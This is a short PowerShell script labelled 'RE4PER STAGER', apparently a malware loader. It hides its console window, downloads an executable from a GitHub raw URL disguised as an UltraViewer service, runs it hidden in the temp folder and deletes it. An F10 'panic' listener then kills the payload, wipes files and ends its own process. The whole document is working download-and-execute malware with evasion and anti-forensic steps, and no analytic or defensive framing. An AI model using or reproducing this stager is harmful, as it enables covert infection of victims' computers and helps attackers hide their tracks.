# ============================================================
# RE4PER STAGER — Fully Self-Contained .ps1 (Hidden + F10 Panic)
# ============================================================

# 1. Self-Hide Immediatly (Hides console window)
$hide = @'
using System;
using System.Runtime.InteropServices;
public class H {
    [DllImport("kernel32.dll")] static extern IntPtr GetConsoleWindow();
    [DllImport("user32.dll")] static extern bool ShowWindow(IntPtr h, int n);
    public static void X() { IntPtr w = GetConsoleWindow(); if (w != IntPtr.Zero) ShowWindow(w, 0); }
}
'@
Add-Type -TypeDefinition $hide
[H]::X()

# 2. Config
$u = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/UltraViewer_Service.exe"
$p = "$env:TEMP\UltraViewer_Service.exe"
$n = "UltraViewer_Service"
$myPid = $PID

# 3. Download & Run Payload Hidden
$w = New-Object System.Net.WebClient
$w.Headers.Add("User-Agent", "Mozilla/5.0")
$w.DownloadFile($u, $p)
$proc = Start-Process $p -WindowStyle Hidden -PassThru
Start-Sleep -Seconds 2
Remove-Item $p -Force -ErrorAction SilentlyContinue

# 4. F10 Key Listener
$key = @'
using System;
using System.Runtime.InteropServices;
using System.Threading;
public class K {
    [DllImport("user32.dll")] static extern short GetAsyncKeyState(int v);
    public static void W() { while ((GetAsyncKeyState(0x79) & 0x8000) == 0) { Thread.Sleep(50); } }
}
'@
Add-Type -TypeDefinition $key

# 5. Wait for F10
[K]::W()

# 6. F10 Triggered — Panic Wipe
if ($proc -and -not $proc.HasExited) { 
    Stop-Process -Id $proc.Id -Force -ErrorAction SilentlyContinue 
}
Get-Process -Name $n -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
Remove-Item $p -Force -ErrorAction SilentlyContinue
Remove-Item "$env:TEMP\~WRL087ds.tmp" -Force -ErrorAction SilentlyContinue

# 7. Kill Own PowerShell Process (Self-Destruct)
Stop-Process -Id $myPid -Force -ErrorAction SilentlyContinue
